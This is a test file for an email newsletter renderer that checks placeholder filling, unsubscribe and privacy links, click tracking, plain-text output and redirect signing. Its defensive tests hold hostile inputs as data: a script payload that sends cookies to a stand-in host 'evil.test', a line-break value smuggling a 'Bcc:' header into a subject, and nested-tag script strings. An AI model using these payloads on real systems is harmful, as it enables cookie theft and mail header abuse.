import { expect, test } from "bun:test";
import { DEFAULT_TEMPLATE } from "./default-template";
import {
  fill,
  fillSubject,
  firstName,
  plainTextOf,
  track,
  wrap,
} from "./render";

/**
 * What a subscriber's own data does when it reaches a letter.
 *
 * The reference executes a full template language with a large function library and warns in
 * its own documentation that this is Turing-complete. These are the tests that
 * say ours is not: what goes in comes out as text, and anything it does not
 * recognise is left alone rather than evaluated.
 */

const ctx = {
  recipient: {
    email: "marta@example.test",
    name: "Marta Villalobos",
    token: "tok123",
    attribs: { town: "Leeds", orders: 3 },
  },
  campaignName: "March news",
  subject: "What's on in March",
  businessName: "Bickerstaff Joinery",
  baseUrl: "https://acme.test",
  archiveUrl: null,
  businessAddress: null,
};

test("a name is a first name when a greeting asks for one", () => {
  expect(firstName("Marta Villalobos")).toBe("Marta");
  expect(firstName(null)).toBe("");
  expect(firstName("  Marta  ")).toBe("Marta");
});

test("the placeholders a body may use are filled", () => {
  const out = fill(
    "Hello {{ first_name }}, from {{ business }}. {{ attribs.town }}, {{ attribs.orders }}.",
    ctx,
  );
  expect(out).toBe("Hello Marta, from Bickerstaff Joinery. Leeds, 3.");
});

test("an attribute nobody set is nothing, not the word undefined", () => {
  expect(fill("[{{ attribs.nickname }}]", ctx)).toBe("[]");
});

test("anything it does not recognise is left exactly as typed", () => {
  // Silently deleting it makes a body that reads wrongly and looks fine, which
  // is worse than one that visibly has a typo in it.
  expect(fill("{{ if .Subscriber.Admin }}boom{{ end }}", ctx)).toBe(
    "{{ if .Subscriber.Admin }}boom{{ end }}",
  );
  expect(fill("{{ Date }}", ctx)).toBe("{{ Date }}");
  // Nor is a name every object inherits: this printed a function's source.
  expect(fill("{{ constructor }}", ctx)).toBe("{{ constructor }}");
});

test("a subscriber's own name cannot put markup in the letter", () => {
  const attacker = {
    ...ctx,
    recipient: {
      ...ctx.recipient,
      name: '<script>fetch("//evil.test?c="+document.cookie)</script>',
    },
  };
  const out = fill("Hello {{ name }}", attacker);
  expect(out).not.toContain("<script>");
  expect(out).toContain("&lt;script&gt;");
});

test("the unsubscribe link is the subscriber's own", () => {
  expect(fill("{{ unsubscribe_url }}", ctx)).toBe(
    "https://acme.test/newsletter/unsubscribe/tok123",
  );
  expect(fill("{{ preferences_url }}", ctx)).toBe(
    "https://acme.test/newsletter/unsubscribe/tok123?manage=1",
  );
});

test("the export-and-delete link rides the same token as unsubscribe", () => {
  expect(fill("{{ privacy_url }}", ctx)).toBe(
    "https://acme.test/newsletter/privacy/tok123",
  );
});

test("the default template's footer carries the privacy link beside unsubscribe", () => {
  const html = wrap({
    body: "<p>Hello</p>",
    template: DEFAULT_TEMPLATE,
    ctx,
  });
  expect(html).toContain("/newsletter/unsubscribe/tok123");
  expect(html).toContain("/newsletter/privacy/tok123");
});

test("the message goes where the template says", () => {
  const html = wrap({
    body: "<p>Hello</p>",
    template: "<html><body><h1>Bickerstaff</h1>{{ content }}</body></html>",
    ctx,
  });
  expect(html).toContain("<h1>Bickerstaff</h1><p>Hello</p>");
});

test("a letter without an unsubscribe line gets one", () => {
  // Mail without one is mail that gets a business's domain blocked.
  const html = wrap({
    body: "<p>Hello</p>",
    template:
      "<html><body>{{ content }}<p>Bickerstaff, Leeds</p></body></html>",
    ctx,
  });
  expect(html).toContain("/newsletter/unsubscribe/tok123");
  expect(html).toContain("/newsletter/privacy/tok123");
});

test("a template that has its own unsubscribe line is not given a second", () => {
  const html = wrap({
    body: "<p>Hello</p>",
    template:
      '<html><body>{{ content }}<a href="{{ unsubscribe_url }}">Stop these</a></body></html>',
    ctx,
  });
  expect(html).toContain("Stop these");
  expect(html.match(/newsletter\/unsubscribe/g)?.length).toBe(1);
});

test("a letter without a postal address gets one, when the business has set one", () => {
  // CAN-SPAM requires a valid physical address on every commercial email.
  const withAddress = { ...ctx, businessAddress: "12 Mill Lane, Leeds" };
  const html = wrap({
    body: "<p>Hello</p>",
    template:
      "<html><body>{{ content }}<p>Bickerstaff, Leeds</p></body></html>",
    ctx: withAddress,
  });
  expect(html).toContain("12 Mill Lane, Leeds");
});

test("nothing is invented when the business has not set an address", () => {
  const html = wrap({
    body: "<p>Hello</p>",
    template:
      "<html><body>{{ content }}<p>Bickerstaff, Leeds</p></body></html>",
    ctx,
  });
  expect(html).not.toContain("business_address");
});

test("a template that already names the address is not given a second", () => {
  const withAddress = { ...ctx, businessAddress: "12 Mill Lane, Leeds" };
  const html = wrap({
    body: "<p>Hello</p>",
    template:
      "<html><body>{{ content }}<p>{{ business_address }}</p></body></html>",
    ctx: withAddress,
  });
  expect(html.match(/12 Mill Lane, Leeds/g)?.length).toBe(1);
});

test("a template with nowhere for the message still sends the message", () => {
  // The one outcome worth guarding against: eleven thousand empty letters.
  const html = wrap({
    body: "<p>The whole point</p>",
    template: "<html><body><h1>Lovely</h1></body></html>",
    ctx,
  });
  expect(html).toContain("The whole point");
  expect(html).not.toContain("Lovely");
});

test("a template asking twice does not send the message twice", () => {
  const html = wrap({
    body: "<p>Once</p>",
    template: "<html><body>{{ content }}{{ content }}</body></html>",
    ctx,
  });
  expect(html.match(/Once/g)?.length).toBe(1);
});

test("a campaign with no template still arrives as a page", () => {
  const html = wrap({ body: "<p>Hi</p>", template: null, ctx });
  expect(html).toContain("<!doctype html>");
  expect(html).toContain("<p>Hi</p>");
  expect(html).not.toContain("{{ content }}");
});

test("links are rewritten to be counted, and the pixel is added", () => {
  const out = track('<a href="https://shop.test/spring">Buy</a>', {
    baseUrl: "https://acme.test",
    campaignId: "c1",
    subscriberToken: "tok123",
    clicks: true,
    views: true,
  });
  expect(out).toContain(
    "/newsletter/click/c1?u=https%3A%2F%2Fshop.test%2Fspring",
  );
  expect(out).toContain("s=tok123");
  expect(out).toContain("/newsletter/view/c1.gif");
});

test("counting without identifying keeps the count and not the person", () => {
  const out = track('<a href="https://shop.test/x">Buy</a>', {
    baseUrl: "https://acme.test",
    campaignId: "c1",
    subscriberToken: null,
    clicks: true,
    views: true,
  });
  expect(out).toContain("/newsletter/click/c1");
  expect(out).not.toContain("s=");
});

test("nothing is rewritten when a business has turned counting off", () => {
  const out = track('<a href="https://shop.test/x">Buy</a>', {
    baseUrl: "https://acme.test",
    campaignId: "c1",
    subscriberToken: "tok",
    clicks: false,
    views: false,
  });
  expect(out).toBe('<a href="https://shop.test/x">Buy</a>');
});

test("a mail link is left alone", () => {
  // A tracking redirect on a mailto: breaks the mail link.
  const out = track('<a href="mailto:us@acme.test">Reply</a>', {
    baseUrl: "https://acme.test",
    campaignId: "c1",
    subscriberToken: "tok",
    clicks: true,
    views: false,
  });
  expect(out).toBe('<a href="mailto:us@acme.test">Reply</a>');
});

test("the same letter as words, for a reader who takes no HTML", () => {
  expect(plainTextOf("<h1>Hello</h1><p>Two &amp; three</p>")).toBe(
    "Hello\nTwo & three",
  );
});

test("plain text has no tag left by a tag, and decodes an entity once", () => {
  // One tag written inside another: taking the inner one out must not leave
  // the outer two halves standing as a tag.
  expect(plainTextOf("a<scr<script>ipt>b</scr</script>ipt>c")).not.toMatch(
    /<\/?script/i,
  );
  expect(plainTextOf("<sty<style>x</style>le>p{}</style>kept")).toBe("kept");
  // Somebody writing about markup: `&amp;lt;` is the text `&lt;`, not `<`.
  expect(plainTextOf("<p>Write &amp;lt; for &lt;</p>")).toBe(
    "Write &lt; for <",
  );
});

/**
 * An unsigned tracked link is not signed at all.
 *
 * `signRedirect` used to fall back to an empty key, which turns a keyed hash into a
 * plain SHA-256 of the campaign id and the URL — a value anybody can compute. The
 * click redirect verifies that value before forwarding, so an empty key reopened
 * precisely the open redirect the signature exists to close: any address somebody
 * appended, forwarded from the business's own domain.
 *
 * It refuses now, the way the SDK's own secret handling refuses rather than running
 * unkeyed. An instance with no `BETTER_AUTH_SECRET` cannot sign a session either,
 * so it is not an instance anybody is using.
 */
test("a tracked link cannot be signed without a secret", async () => {
  const { signRedirect, MissingRedirectSecret } = await import("./render");
  const before = process.env.BETTER_AUTH_SECRET;

  process.env.BETTER_AUTH_SECRET = "";
  expect(() => signRedirect("campaign", "https://example.test")).toThrow(
    MissingRedirectSecret,
  );

  // And with one, it signs — and the signature depends on the key, which is the
  // property an empty one destroys.
  process.env.BETTER_AUTH_SECRET = "a-real-secret";
  const first = signRedirect("campaign", "https://example.test");
  process.env.BETTER_AUTH_SECRET = "a-different-secret";
  const second = signRedirect("campaign", "https://example.test");
  expect(first).not.toBe(second);

  // Unset again when it was unset: an empty string is a value, and the

  // next suite in this process would build its addresses from it.

  if (before === undefined)
    Reflect.deleteProperty(process.env, "BETTER_AUTH_SECRET");
  else process.env.BETTER_AUTH_SECRET = before;
});

test("a subject is filled as words, not as HTML", () => {
  const withName = {
    ...ctx,
    businessName: "Barker & Pawski",
    recipient: { ...ctx.recipient, name: "Siobhan O'Brien" },
  };
  expect(
    fillSubject("{{ first_name }}, news from {{ business }}", withName),
  ).toBe("Siobhan, news from Barker & Pawski");
  // The body is still escaped.
  expect(fill("{{ business }}", withName)).toBe("Barker &amp; Pawski");
});

test("a subscriber's attribute cannot add a line to the subject", () => {
  const sneaky = {
    ...ctx,
    recipient: {
      ...ctx.recipient,
      attribs: { city: "Leeds\r\nBcc: someone@example.com" },
    },
  };
  expect(fillSubject("News for {{ attribs.city }}", sneaky)).toBe(
    "News for Leeds Bcc: someone@example.com",
  );
});

test("a letter that only mentions unsubscribing still gets the link", () => {
  const html = wrap({
    body: "<p>Reply to this email to unsubscribe.</p>",
    template: "<html><body>{{ content }}</body></html>",
    ctx,
  });
  expect(html).toContain("/newsletter/unsubscribe/tok123");
});
